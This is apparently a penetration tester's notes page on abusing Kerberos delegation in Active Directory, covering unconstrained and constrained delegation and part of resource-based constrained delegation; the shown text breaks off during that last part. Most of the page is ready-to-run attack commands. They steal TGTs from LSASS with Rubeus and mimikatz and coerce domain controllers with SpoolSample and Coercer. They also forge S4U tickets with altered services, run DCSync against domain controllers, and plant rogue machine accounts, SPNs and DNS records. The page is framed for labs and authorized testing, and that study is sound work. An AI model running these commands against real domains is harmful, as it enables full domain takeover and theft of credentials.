# 🎭 Active Directory – Kerberos Delegation Abuse

> 📝 Notes on Kerberos Delegation attacks in every variant: **Unconstrained** (waiting for an admin, Coercion, HTTP, from Linux, and on a **user account** with krbrelayx), **Constrained** (with and without Protocol Transition, `tgtdeleg`, `/altservice`, Bronze Bit), and **RBCD** in every case: when you control a **computer**, a **new machine**, a **user with an SPN**, a **user without an SPN** or a **gMSA**, and when your Write is on a **computer / user / gMSA**.
> 📚 Based on these articles: The Hacker Recipes, dirkjanm (krbrelayx), Elad Shamir (Wagging the Dog), James Forshaw (SPN-less RBCD), Synacktiv, and a GOAD writeup.
> ⚠️ For use in labs and authorized tests only.
> 💡 Diagrams written in `mermaid`: in Notion, click the block and choose **Preview**.

## 🔑 OPSEC key

| Symbol | Meaning |
|---|---|
| 🟢 | Quiet: hard to detect |
| 🟡 | Medium: may get logged |
| 🔴 | Loud: easily detected (MDI / SIEM) |

---

# 🧭 0. What is Delegation?

📌 **The idea:** Kerberos Delegation lets a server **reuse the user's credentials** to reach resources on **another server** as that user. It matters in multi-tier applications with a **Kerberos Double Hop**: the user logs on to a **web server** (the first hop), and the web server talks to a **database server** (the second hop) **as the user**. The point of delegation = **impersonating the user**.

| Type | Where it is configured | Its marker in AD | What the first hop can reach | Who can configure it |
|---|---|---|---|---|
| **Unconstrained** | On the front-end | UAC `TRUSTED_FOR_DELEGATION` (524288) → `TrustedForDelegation = True` | **Any service on any machine** | DA (`SeEnableDelegationPrivilege`) |
| **Constrained + Protocol Transition** | On the front-end | `TRUSTED_TO_AUTH_FOR_DELEGATION` (16777216) + `msDS-AllowedToDelegateTo` | Only the listed SPNs (without the user using Kerberos) | DA |
| **Constrained – Kerberos only** | On the front-end | `msDS-AllowedToDelegateTo` **without** the flag | The listed SPNs, but the user must have used Kerberos | DA |
| **RBCD** | On **the resource itself** | `msDS-AllowedToActOnBehalfOfOtherIdentity` (`PrincipalsAllowedToDelegateToAccount`) | That resource only | **Anyone with Write on the resource** ⚠️ |

```powershell
# every delegation setting for a given machine in one command (AD Module)
Get-ADComputer "IIS" -Properties TrustedForDelegation,TrustedToAuthForDelegation,msDS-AllowedToDelegateTo,PrincipalsAllowedToDelegateToAccount
```

---

# 1️⃣ Unconstrained Delegation

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)
[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)
[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## The idea

- When Unconstrained is enabled on a service account, the service can reach **any service on any resource** in the domain as the user.
- The DC puts the **user's TGT inside the TGS** going to that server (step 4). On the server, the TGT is extracted from the TGS and stored in **LSASS** → the server reuses it to reach anything as the user.
- 🔬 **A precise detail (dirkjanm):** the forwarded TGT is not inside the ticket itself; it is sent as a `KRB_CRED` inside the **Authenticator** of the AP-REQ (checksum type `32771`), encrypted with the session key.
- 🎯 **Abuse:** if you compromise an Unconstrained server and any **Domain Admin** (or **the DC's own account**) authenticates to it → their TGT is in LSASS → you steal it → you become them.

**Requirements:**
1. A machine (or user) with Unconstrained Delegation.
2. **Local Admin** on that machine (to read LSASS), or control of **the user account** itself (see 1.6).
3. A privileged user who authenticates to the machine (by waiting or by force).

## 1.1 Enumeration

```powershell
# PowerView
Get-DomainComputer -Unconstrained | select samaccountname,dnshostname
Get-DomainComputer -Unconstrained -Properties DnsHostName
Get-NetComputer -Unconstrained                                # old PowerView

# AD Module
Get-ADComputer -Filter {TrustedForDelegation -eq $True}
Get-ADUser -Filter {TrustedForDelegation -eq $True}           # users with Unconstrained (case 1.6)
# exclude DCs: primaryGroupID 515 = Domain Computers (DCs = 516)
Get-ADComputer -Filter {TrustedForDelegation -eq $true -and primarygroupid -eq 515} -Properties trustedfordelegation,serviceprincipalname,description

# LDAP filter (any tool)
Get-ADComputer -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=524288)"
```

```text
# BloodHound (Cypher)
MATCH (c {unconstraineddelegation:true}) RETURN c
```

📌 **Explanation:**
- DCs are always Unconstrained by default. **Ignore them**; ordinary servers are what you care about.
- `Unconstrained = TrustedForDelegation`, and `Constrained + protocol transition = TrustedToAuthForDelegation`.
- 💡 **The next step:** find who is **admin** on that machine (`Find-LocalAdminAccess`, BloodHound `AdminTo`, or a user on whom you hold WriteDACL / an ACL).

🕵️ **OPSEC:** 🟢 An ordinary LDAP query.

## 1.2 Method 1: wait for an admin (or monitor)

```powershell
# list the tickets present in LSASS
Rubeus.exe triage
Rubeus.exe dump /user:Administrator /service:krbtgt /nowrap

# or mimikatz: export every ticket and use the admin's
SafetyKatz.exe "sekurlsa::tickets /export" "exit"
SafetyKatz.exe "kerberos::ptt C:\...\[0;2ceb8b3]-2-0-60a10000-Administrator@krbtgt-DOLLARCORP.MONEYCORP.LOCAL.kirbi" "exit"

# monitor until the admin logs on (every 5 seconds)
Rubeus.exe monitor /interval:5 /targetuser:Administrator /nowrap
# old PowerView (2.x): wait 100 seconds and look for Administrator every 5 seconds
Invoke-UserHunter -ComputerName <compromised-computer> -Poll 100 -UserName Administrator -Delay 5 -Verbose
```

📌 **Explanation:** This is slow and depends on luck → which is why **Coercion** (1.3) is far better.

## 1.3 Method 2: Coercion (forcing the DC to connect to you) ⭐

**Coercion protocols:**

| Protocol | Service | Running by default? | Tool |
|---|---|---|---|
| **MS-RPRN** (Printer Bug) | Print Spooler | ✅ on Server | SpoolSample / `MS-RPRN.exe` / `printerbug.py` |
| **MS-EFSR** (PetitPotam) | EFS RPC | ✅ (depending on patches) | PetitPotam / Coercer |
| **MS-WSP** | Windows Search | ❌ (default on Client OS) | WSPCoerce |
| **MS-DFSNM** | DFS Namespaces | ❌ **detected by MDI** | DFSCoerce |
| **MS-FSRVP** | File Server VSS Agent | ❌ | ShadowCoerce |
| **All of them together** | — | — | **Coercer** (tries every method) |

[![GitHub](https://img.shields.io/badge/GitHub-leechristensen%2FSpoolSample-181717?logo=github)](https://github.com/leechristensen/SpoolSample)
[![GitHub](https://img.shields.io/badge/GitHub-p0dalirius%2FCoercer-181717?logo=github)](https://github.com/p0dalirius/Coercer)
[![GitHub](https://img.shields.io/badge/GitHub-topotam%2FPetitPotam-181717?logo=github)](https://github.com/topotam/PetitPotam)

```powershell
# 1) on the Unconstrained server (admin): Rubeus monitors for new DC TGTs
Rubeus.exe monitor /interval:5 /targetuser:DCORP-DC$ /nowrap

# 2) from any machine as a domain user: force the DC to connect to the server
MS-RPRN.exe \\dcorp-dc.dollarcorp.moneycorp.local \\dcorp-appsrv.dollarcorp.moneycorp.local
SpoolSample.exe PDC IIS
WSPCoerce.exe DCORP-DC DCORP-APPSRV
DFSCoerce.exe -t dcorp-dc -l dcorp-appsrv
```

```bash
# from Linux: Coercer tries every protocol (MS-RPRN, MS-EFSR, MS-DFSNM...)
coercer coerce -u <user> -d north.sevenkingdoms.local -p '<password>' -t kingslanding.sevenkingdoms.local -l winterfell --always-continue
```

![SpoolSample](../images/deleg-spoolsample.png)
*`SpoolSample.exe pdc iis`: there is no useful output, but the authentication happens in the background.*

![Rubeus monitor – the DC's TGT arrived](../images/deleg-rubeus-monitor-dc.png)
*`Rubeus monitor` on `winterfell` caught **the `KINGSLANDING$` TGT** (the DC). Note the flags: **`forwarded, forwardable`** = this is a TGT forwarded by delegation.*

```powershell
# 3) use the DC$ TGT (elevated) and run DCSync
Rubeus.exe ptt /ticket:<base64 TGT of DC$>
# or save it as .kirbi
[IO.File]::WriteAllBytes("C:\PDC.kirbi", [Convert]::FromBase64String("<base64>"))
mimikatz.exe "privilege::debug" "kerberos::ptt PDC.kirbi" "lsadump::dcsync /domain:wargrey.mon /user:Administrator" "exit"
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"
```

![Rubeus monitor – the PDC$ TGT](../images/deleg-rubeus-monitor-pdc.png)
*The same move in another lab: the **`PDC$@WARGREY.MON`** TGT arrived after `SpoolSample.exe PDC IIS`.*

📌 **Explanation:**
- The TGT of **the DC account** (`DC$`) does not give you a shell on the DC, but DC accounts hold **Replication rights** → **DCSync** directly.
- `RpcRemoteFindFirstPrinterChangeNotificationEx failed. Error Code 1722` = **normal**.
- You need traffic on **445** from your machine to the DC, and from the DC to your server.

> 🧪 **GOAD scenario (writeup: mayfly – GOADv2 part 10): from child to parent**
> 1. `winterfell` (the DC of the child `north.sevenkingdoms.local`) has Unconstrained (every DC does), and we have a session on it as `eddard.stark` (admin).
> 2. On `winterfell`: `Rubeus.exe monitor /monitorinterval:10 /targetuser:kingslanding$ /nowrap`.
> 3. From Linux as `arya.stark` (any domain user): `coercer coerce ... -t kingslanding.sevenkingdoms.local -l winterfell`.
> 4. **The `KINGSLANDING$` TGT** (the parent's DC) arrived → we converted it to ccache → `secretsdump.py -k` against the **parent domain** 👑 (see 1.5).

🕵️ **OPSEC:** 🔴 MS-DFSNM is detected by MDI. A DC account's TGT used from another machine + DCSync = alerts. MS-RPRN only works if the Spooler is running on the DC.

## 1.4 Method 3: HTTP Authentication (get the admin to open your site)

📌 **The idea:** if the Unconstrained server runs **IIS / a web app** with Windows Authentication, every user who opens the site sends **their TGT** along with the TGS. If the admin opens it (or you can run a command in their context) → you have the TGT.

```powershell
# in the admin's context (or any user whose TGT you want to steal)
Invoke-WebRequest http://iis.wargrey.mon -UseDefaultCredentials -UseBasicParsing
```

![The admin authenticating to IIS](../images/deleg-http-auth-prompt.png)
*The admin opens `iis.wargrey.mon` in the browser → Windows Authentication → their TGT was sent to the Unconstrained server.*

```powershell
# on the server: export the tickets and use the admin's TGT
.\mimikatz.exe "privilege::debug" "sekurlsa::tickets /export" "exit"
.\mimikatz.exe "privilege::debug" "kerberos::ptt [0;14239a]-2-0-60a10000-Administrator@krbtgt-WARGREY.MON.kirbi" "exit"
klist
dir \\pdc\c$
.\PsExec64.exe \\pdc cmd
```

![kerberos::ptt with the admin's ticket](../images/deleg-mimikatz-ptt.png)
*`kerberos::ptt` with the `.kirbi` file of **Administrator@krbtgt-WARGREY.MON** → `OK`.*

![klist and dir on the DC](../images/deleg-klist-dir.png)
*`klist` shows **a TGT for Administrator** with the flags `forwardable forwarded` → `dir \\pdc\c$` works = **Domain Admin**.*

## 1.5 From Linux: converting and using the ticket

[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)

```bash
# the base64 from Rubeus (remove spaces and newlines) → kirbi → ccache
cat b64.txt | base64 -d > ticket.kirbi
ticketConverter.py ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
# DCSync with the DC$ ticket
secretsdump.py -k -no-pass SEVENKINGDOMS.LOCAL/'KINGSLANDING$'@KINGSLANDING
secretsdump.py -k -no-pass -just-dc dc.domain.local
```

📌 **Explanation:** Rubeus/mimikatz use **`.kirbi`**, and impacket uses **`.ccache`**; `ticketConverter.py` converts in both directions.

## 1.6 Unconstrained on a **User Account** (krbrelayx)

[![GitHub](https://img.shields.io/badge/GitHub-dirkjanm%2Fkrbrelayx-181717?logo=github)](https://github.com/dirkjanm/krbrelayx)

📌 **The idea:** if Unconstrained is set on a **service user** (such as `sqlserv`) rather than a machine, there is no machine to run Rubeus on. The solution: make **your own machine** "become" that service: add an **SPN** to the user pointing to your hostname, create a **DNS record** for that hostname with your IP, and run **krbrelayx** with the user's key so it decrypts the tickets and extracts the TGT.

![Unconstrained on a user account – krbrelayx](../images/diag-unconstrained-user.png)
*(1) `addspn.py` adds `HOST/attacker...` to the user → (2) `dnstool.py` creates an A record with your IP → (3) krbrelayx with the user's key → (4) coerce the DC → (5) the DC sends an AP-REQ containing the forwarded TGT → (6) krbrelayx decrypts it and saves **the DC$ TGT** → (7) DCSync.*

**Requirements:** the password (or NT hash) of the user with Unconstrained, + the right to **write its SPN** (the user itself, Account Operators, or OU delegation), + any domain user being able to add DNS records (the default).

```bash
# 1) an SPN on the user pointing to your hostname
addspn.py -u 'DOMAIN\user' -p '<password>' -t sqlserv -s HOST/attacker.domain.local dc.domain.local
# 2) a DNS record for that hostname (wait ~3 minutes for it to resolve)
dnstool.py -u 'DOMAIN\user' -p '<password>' -r attacker.domain.local -d <attacker_IP> --action add dc.domain.local
nslookup attacker.domain.local
# 3) run krbrelayx with the user's key (salt = REALM + sAMAccountName, exact case)
krbrelayx.py --krbsalt DOMAIN.LOCALsqlserv --krbpass '<password>'
#   or: krbrelayx.py -hashes :<NThash>     |   krbrelayx.py -aesKey <AES256>
# 4) force the DC to connect to attacker.domain.local
printerbug.py 'domain.local/user:<password>'@dc.domain.local attacker.domain.local
# 5) the TGT was saved as ccache → DCSync
export KRB5CCNAME='DC$@DOMAIN.LOCAL_krbtgt@DOMAIN.LOCAL.ccache'
secretsdump.py -k -no-pass -just-dc dc.domain.local
```

📌 **Explanation:**
- **The salt:** for a user = `REALM` + the `sAMAccountName` (case-sensitive), and for a machine account = `REALM` + `host` + the FQDN in lowercase. User tickets are usually RC4 (NT hash), and machine tickets AES256.
- If Unconstrained is on a **machine** where you are not admin but you have its key: plain `addspn.py` fails (the Validated write only allows SPNs matching the hostname) → use **`--additional`** (it writes to `msDS-AdditionalDnsHostName`).
- krbrelayx can also **relay** to LDAP (`-t ldap://dc --escalate-user <user>`) instead of saving the ticket.

> 🧪 **Scenario (dirkjanm – Relaying Kerberos):** the user `helpdesk` has rights on an OU containing the service account **`sqlserv`** (with Unconstrained) → `addspn.py -t sqlserv -s http/evil.internal.corp` + `dnstool.py -r evil.internal.corp` → `krbrelayx.py --krbsalt INTERNAL.CORPsqlserv --krbpass <password>` → coerce the DC → **the DC's TGT** → DCSync.

🕵️ **OPSEC:** 🟡 / 🔴 An SPN change (Event 5136) + a new DNS record + coercion: all of it is logged.

---

# 2️⃣ Constrained Delegation

## The idea

- It lets the first hop reach **only specific services** on **specific machines** as the user (a list of SPNs in **`msDS-AllowedToDelegateTo`**).
- **Protocol Transition** (`TRUSTED_TO_AUTH_FOR_DELEGATION` = "Use any authentication protocol"): when the user logs on **without Kerberos** (NTLM / forms...), the service can still convert the request to Kerberos.
- Impersonation uses the **S4U (Service for User)** extension:
  - **S4U2Self:** the service gets a **TGS to itself** as any user, **with just the name, no password**. That ticket is **forwardable** only if the `TRUSTED_TO_AUTH_FOR_DELEGATION` flag is present.
  - **S4U2Proxy:** the service presents that ticket and gets a **TGS for another service** as the user. The allowed services = those in `msDS-AllowedToDelegateTo`.

🎯 **Abuse:** if you have **the service account** (its password, hash or AES key, or even **code execution** as it), you can reach the services in `msDS-AllowedToDelegateTo` **as any user** (even Domain Admin).

## 2.1 Enumeration

```powershell
# PowerView – users and machines with Constrained
Get-DomainUser -TrustedToAuth | select samaccountname,msds-allowedtodelegateto,useraccountcontrol
Get-DomainComputer -TrustedToAuth | select samaccountname,msds-allowedtodelegateto,useraccountcontrol

# AD Module (returns both: with and without protocol transition)
Get-ADObject -Filter {msDS-AllowedToDelegateTo -ne "$null"} -Properties msDS-AllowedToDelegateTo,TrustedToAuthForDelegation
```

🕵️ **OPSEC:** 🟢 Ordinary LDAP.

## 2.2 With Protocol Transition: you have the hash / AES

```powershell
# TGT + S4U2Self + S4U2Proxy in one command
Rubeus.exe s4u /user:websvc /aes256:<AES256> /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.LOCAL" /ptt

# or in two steps: the TGT first, then s4u with it
Rubeus.exe asktgt /user:websvc /domain:dollarcorp.moneycorp.local /aes256:<AES256> /nowrap
Rubeus.exe s4u /ticket:<base64 TGT> /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.LOCAL" /ptt

klist
dir \\dcorp-mssql.dollarcorp.moneycorp.local\c$
```

```bash
# Linux (impacket)
getST.py -spn 'CIFS/winterfell' -impersonate Administrator -dc-ip <DC_IP> 'north.sevenkingdoms.local/jon.snow:<password>'
export KRB5CCNAME=Administrator@CIFS_winterfell@NORTH.SEVENKINGDOMS.LOCAL.ccache
smbclient.py -k -no-pass north.sevenkingdoms.local/Administrator@winterfell
```

## 2.3 With Protocol Transition: **no** hash (just code execution as the service account)

📌 **The idea:** if you are running **as** the service account (for example a shell from the web app it runs) and do not have its password, **`tgtdeleg`** abuses GSS-API and gives you a **valid TGT (with the session key)** for the current user **without elevation**, and then you use `s4u` with it.

```powershell
Rubeus.exe tgtdeleg /nowrap
Rubeus.exe s4u /ticket:<TGT from tgtdeleg> /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.LOCAL" /ptt
```

> 🔗 **`tgtdeleg` failed?** Credential Guard is the usual reason. The cause and the alternatives are in [AD-Credential-Dumping](AD-Credential-Dumping.md), section 3️⃣.

## 2.4 The big trick: `/altservice` (the SPN is not encrypted)

📌 **The idea:** the service name (`sname`) in the TGS sits **outside the encrypted part** → you can request a ticket for an allowed service (such as `TIME`) and rename it to any other service **on the same machine** (they are all encrypted with the same machine account key).

| Service (SPN) | What it gives you |
|---|---|
| **CIFS** | The file shares (`dir \\host\c$`), and with **HOST** → PsExec |
| **HOST** | Scheduled Tasks, PsExec (with CIFS), WMI (with **RPCSS**) |
| **HTTP** | **WinRM / PowerShell Remoting** (`winrs`, `Enter-PSSession`) |
| **LDAP** | on a DC → **DCSync** 👑 |
| **MSSQLSvc** | **sysadmin** on the SQL Server |
| **RPCSS** | WMI (with HOST) |

```powershell
# delegation to TIME on the DC → we change it to LDAP → DCSync
Rubeus.exe s4u /user:dcorp-adminsrv$ /aes256:<AES256> /impersonateuser:Administrator /msdsspn:time/dcorp-dc.dollarcorp.moneycorp.LOCAL /altservice:ldap /ptt
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"

# more than one service at once
Rubeus.exe s4u /ticket:<ticket> /impersonateuser:Administrator /msdsspn:cifs/pdc /altservice:HTTP,HOST,CIFS /domain:wargrey.mon /dc:pdc.wargrey.mon /ptt
```

💡 **Impersonate the DC account itself for DCSync:** if the Administrator is in **Protected Users** or marked "sensitive" (S4U will fail), impersonate **the DC's machine account** (`DC$`): machine accounts are rarely protected, and they hold Replication rights:

```powershell
Rubeus.exe s4u /user:jon.snow /aes256:<AES256> /impersonateuser:winterfell$ /msdsspn:CIFS/winterfell.north.sevenkingdoms.local /altservice:ldap /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
SafetyKatz.exe "lsadump::dcsync /user:north\krbtgt" "exit"
```

> 🧪 **GOAD scenario: `jon.snow` → `CIFS/winterfell`**
> `jon.snow` has Constrained **with protocol transition** to `CIFS/winterfell` (the DC of north) → `Rubeus asktgt /user:jon.snow /rc4:<hash>` → `s4u /impersonateuser:administrator /msdsspn:CIFS/winterfell /ptt` → or with `/impersonateuser:winterfell$ /altservice:ldap` → DCSync for `north.sevenkingdoms.local`.

## 2.5 Without Protocol Transition ("Kerberos only"): the RBCD trick

📌 **The problem:** without `TRUSTED_TO_AUTH_FOR_DELEGATION`, the service's **S4U2Self** ticket is **not forwardable** → S4U2Proxy rejects it (`KDC_ERR_BADOPTION`) → a normal `Rubeus s4u` **fails**.

📌 **The solution (Elad Shamir – Wagging the Dog):** the output of **RBCD** is always **forwardable** (even if the S4U2Self ticket was not). So we configure RBCD **on the service account itself** (SVC_B) from an account we control (FAKE$) → get a forwardable ticket to SVC_B → use it as an **additional ticket** in SVC_B's normal S4U2Proxy.

![Constrained Kerberos-only – the RBCD trick](../images/diag-constrained-kerbonly.png)
*(1) RBCD on SVC_B allows FAKE$ → (2-3) FAKE$ gets a **forwardable TGS** for Administrator on SVC_B → (4) SVC_B performs S4U2Proxy with that ticket to the target in `msDS-AllowedToDelegateTo` → (5-6) an Administrator ticket for the target + `altservice`.*

**Requirements:** the keys of **SVC_B** (the Constrained account) + **Write** on SVC_B (to configure RBCD on it) + another account with an SPN or `$` (FAKE$).

```bash
# GOAD: castelblack$ has Constrained (Kerberos only) to HTTP/winterfell
addcomputer.py -computer-name 'rbcd_const$' -computer-pass '<pass>' -dc-ip <DC_IP> 'north.sevenkingdoms.local/<user>:<password>'
rbcd.py -delegate-from 'rbcd_const$' -delegate-to 'castelblack$' -dc-ip <DC_IP> -action write 'north.sevenkingdoms.local/<user>:<password>'
# (1) FAKE$ → a forwardable ticket for administrator on castelblack
getST.py -spn 'host/castelblack' -impersonate administrator -dc-ip <DC_IP> 'north.sevenkingdoms.local/rbcd_const$:<pass>'
# (2) castelblack$ → S4U2Proxy with that ticket as the additional ticket + altservice
getST.py -spn 'http/winterfell' -impersonate administrator -altservice 'cifs/winterfell' -additional-ticket administrator@host_castelblack@NORTH.SEVENKINGDOMS.LOCAL.ccache -hashes :<castelblack$ NT> -dc-ip <DC_IP> 'north.sevenkingdoms.local/castelblack$'
export KRB5CCNAME=administrator@cifs_winterfell@NORTH.SEVENKINGDOMS.LOCAL.ccache
wmiexec.py -k -no-pass north.sevenkingdoms.local/administrator@winterfell
```

```powershell
# the same idea with Rubeus: /tgs passes the forwardable ticket to S4U2Proxy
Rubeus.exe s4u /user:rbcd_const$ /rc4:<hash> /impersonateuser:administrator /msdsspn:host/castelblack /nowrap
Rubeus.exe s4u /user:castelblack$ /aes256:<AES256> /tgs:<ticket from previous step> /msdsspn:http/winterfell /altservice:cifs /ptt
```

⚠️ **Notes:**
- The "**self-RBCD**" version (SVC_B configuring RBCD for itself, since machine accounts can write their own attribute) was **closed** by Microsoft around August/September 2022, so a **second** account (FAKE$) is required.
- Classic Constrained takes priority over RBCD **on the same account**.

## 2.6 Bronze Bit (CVE-2020-17049): for reference

📌 **The idea:** the **Forwardable** flag inside the S4U2Self ticket is encrypted with the service key **but not covered by the PAC signature** → with the service's **original key** you decrypt the ticket, flip the flag to 1 and re-encrypt it → it gets past **Kerberos-only** and **Protected Users / sensitive**.

```powershell
Rubeus.exe s4u /user:svc /aes256:<AES256> /impersonateuser:Administrator /msdsspn:cifs/target /bronzebit /ptt
```
```bash
getST.py -spn cifs/target -impersonate Administrator -force-forwardable -hashes :<NT> 'domain/svc'
```

⚠️ **Closed** in the November/December 2020 updates (KB4598347, a new ticket signature in MS-PAC). It only works on old, unpatched DCs.

## 2.7 S4U2Self to yourself and across domains (for reference)

- **`/self`:** if you have the keys of a **machine account**, S4U2Self alone gives you a ticket for any user (even in Protected Users) **to that same machine** → with `/altservice:host/<machine>` or `cifs/<machine>` you become **admin on the machine** (useful after Shadow Credentials on a machine).
- **S4U2Self referral across domains:** with just the trust key, Rubeus treats the ticket given in `/ticket` as a referral:

```powershell
Rubeus.exe s4u /self /targetdomain:internal.zeroday.lab /dc:idc1.internal.zeroday.lab /impersonateuser:external.admin /domain:external.zeroday.lab /altservice:host/isql1.internal.zeroday.lab /nowrap /ticket:C:\temp\s4u2self-referral.kirbi
```

🕵️ **OPSEC (all of Constrained):** 🟡 S4U is logged as **4769** (S4U2Self: the account = the service; S4U2Proxy: the Transited Services field is not empty). MDI watches for unusual S4U. DCSync afterwards is 🔴.

---

# 3️⃣ Resource-Based Constrained Delegation (RBCD)

## The idea

- **In Unconstrained and Constrained:** the front-end **is told** what it may delegate to.
- **In RBCD:** the resource (the machine) **decides for itself** whom it trusts.
- RBCD resembles Constrained in concept, but **the implementation differs**. Most importantly, it only needs **Write**, not DA.
- There is no GUI for it in ADUC; it can only be set through PowerShell / LDAP.

![RBCD – the overall flow](../images/diag-rbcd-flow.png)
*(1) You write the SID of an account you control (SVC$) into the target's `msDS-AllowedToActOnBehalfOfOtherIdentity` → (2-3) a TGT for SVC$ → (4-5) **S4U2Self** as Administrator → (6) **S4U2Proxy**, where the KDC checks that SVC$ is in the attribute → (7) a TGS for Administrator on the target → (8) Pass-the-Ticket.*

**🎯 Requirements (just two things):**
1. **Write** on the target object: `GenericWrite`, `GenericAll`, `WriteProperty` (on this attribute or all attributes), or `WriteDACL` / `Owner` (grant yourself the right first).
2. **The Kerberos key of one account** that can act as the delegating principal (SVC$): see **cases A-E** below.
- The DC must be **Server 2012** or newer.

## 3.1 Enumeration

```powershell
# every machine the current user has rights on (PowerView)
Get-DomainComputer | Get-ObjectAcl -ResolveGUIDs | Foreach-Object {$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier.value) -Force; $_} | Foreach-Object {if ($_.Identity -eq $("$env:UserDomain\$env:Username")) {$_}}

# or for a specific user you control
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match 'ciadmin'}

# machines that currently have RBCD configured
Get-DomainComputer -Properties DNSHostName,msDS-AllowedToActOnBehalfOfOtherIdentity | ?{$_.'msDS-AllowedToActOnBehalfOfOtherIdentity' -ne $null}
Get-DomainRBCD                                                                    # PowerView dev
Get-ADComputer -Filter * -Properties PrincipalsAllowedToDelegateToAccount | ?{$_.PrincipalsAllowedToDelegateToAccount}

# MachineAccountQuota (how many machines any user can add – default 10)
Get-ADObject (Get-ADDomain).DistinguishedName -Properties ms-DS-MachineAccountQuota
```

```bash
# Linux
rbcd.py -delegate-to 'TARGET$' -dc-ip <DC_IP> -action read 'domain.local/user:<password>'
nxc ldap <DC_IP> -d domain.local -u user -p '<password>' -M maq
```

```text
# BloodHound: edges such as GenericWrite / GenericAll / WriteAccountRestrictions on a Computer
MATCH p=(u)-[:GenericWrite|GenericAll|WriteAccountRestrictions|AllowedToAct]->(c:Computer) RETURN p
```

## 3.2 All the cases: who can be the Delegating Principal?

![RBCD – the cases](../images/diag-rbcd-cases.png)
*The KDC must be able to issue a ticket to SVC$ in S4U2Self → so SVC$ must have an **SPN** or a name that **ends in `$`** (any computer / gMSA). For an ordinary user without an SPN → the **SPN-less** trick.*

| Case | What you control | How to get the key | Notes |
|---|---|---|---|
| **A** | A machine where you are **admin** | `sekurlsa::ekeys` → the AES256 of `HOST$` | The easiest and quietest |
| **B** | **A new machine** (MAQ = 10) | You set the password yourself | Needs MAQ > 0; creating a machine is 🔴 |
| **C** | **A user with an SPN** | Kerberoast + crack, dump, Shadow Credentials | Exactly like A |
| **D** | **A user without an SPN** | Its password / NT hash | Add an SPN if you can, otherwise **SPN-less** (breaks the account) |
| **E** | **gMSA** | You read `msDS-ManagedPassword` | Its name ends in `$` → S4U2Self works |

## 3.3 Case A: a machine where you are admin

```powershell
# 1) configure RBCD on the target (AD Module or PowerView)
$comps = 'dcorp-student1$','dcorp-student2$'
Set-ADComputer -Identity dcorp-mgmt -PrincipalsAllowedToDelegateToAccount $comps
Set-DomainRBCD -Identity dcorp-mgmt -DelegateFrom 'dcorp-student1$|dcorp-student2$' -Verbose
Get-DomainRBCD

# 2) your machine account's keys (admin on it) – must be the domain account (domain SID), not a local one
SafetyKatz.exe "sekurlsa::ekeys" "exit"             # the AES256 of DCORP-STUDENTX$

# 3) S4U as Administrator on the target
Rubeus.exe s4u /user:dcorp-studentx$ /aes256:<AES256> /msdsspn:http/dcorp-mgmt /impersonateuser:administrator /ptt
winrs -r:dcorp-mgmt cmd.exe
```

📌 **Explanation:**
- ⚠️ `Set-ADComputer -PrincipalsAllowedToDelegateToAccount` **overwrites** the value: in a shared lab add every student's machine, and in an engagement **record the original value and restore it**.
- `http` → WinRM. Want SMB? `/msdsspn:cifs/dcorp-mgmt` or `/altservice:cifs,host,http`.

## 3.4 Case B: a new machine (MachineAccountQuota)

[![GitHub](https://img.shields.io/badge/GitHub-Kevin--Robertson%2FPowermad-181717?logo=github)](https://github.com/Kevin-Robertson/Powermad)

📌 **The idea:** not admin on any machine? Any domain user can add up to **10 machines** (`ms-DS-MachineAccountQuota`). You set the password → you have the key, and the new machine's name ends in `$` and has SPNs.

```powershell
# 1) create a new machine (Powermad – through LDAP, created with SPNs)
Import-Module .\Powermad.ps1
New-MachineAccount -MachineAccount FAKE01 -Password $(ConvertTo-SecureString '<Password>' -AsPlainText -Force) -Verbose
$ComputerSid = Get-DomainComputer FAKE01 -Properties objectsid | Select -Expand objectsid

# 2) configure RBCD: the easy way (AD Module)
Set-ADComputer -Identity TARGET -PrincipalsAllowedToDelegateToAccount FAKE01$

# 2-alternative) the raw way (PowerView): build a security descriptor containing the new machine's SID
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($ComputerSid))"
$SDBytes = New-Object byte[] ($SD.BinaryLength); $SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer TARGET | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

# confirm
$RawBytes = Get-DomainComputer TARGET -Properties 'msds-allowedtoactonbehalfofotheridentity' | select -expand msds-allowedtoactonbehalfofotheridentity
(New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $RawBytes, 0).DiscretionaryAcl

# 3) convert the password to a hash and run S4U
Rubeus.exe hash /password:'<Password>' /user:FAKE01$ /domain:domain.local
Rubeus.exe s4u /user:FAKE01$ /rc4:<RC4> /impersonateuser:Administrator /msdsspn:cifs/target.domain.local /altservice:cifs,host,http,ldap /ptt
dir \\target.domain.local\c$
```

```bash
# Linux (impacket)
addcomputer.py -computer-name 'FAKE01$' -computer-pass '<Password>' -dc-host <DC> -domain-netbios DOMAIN 'domain.local/user:<password>'
rbcd.py -delegate-from 'FAKE01$' -delegate-to 'TARGET$' -dc-ip <DC_IP> -action write 'domain.local/user:<password>'
getST.py -spn 'cifs/target.domain.local' -impersonate Administrator -dc-ip <DC_IP> 'domain.local/FAKE01$:<Password>'
export KRB5CCNAME=Administrator@cifs_target.domain.local@DOMAIN.LOCAL.ccache
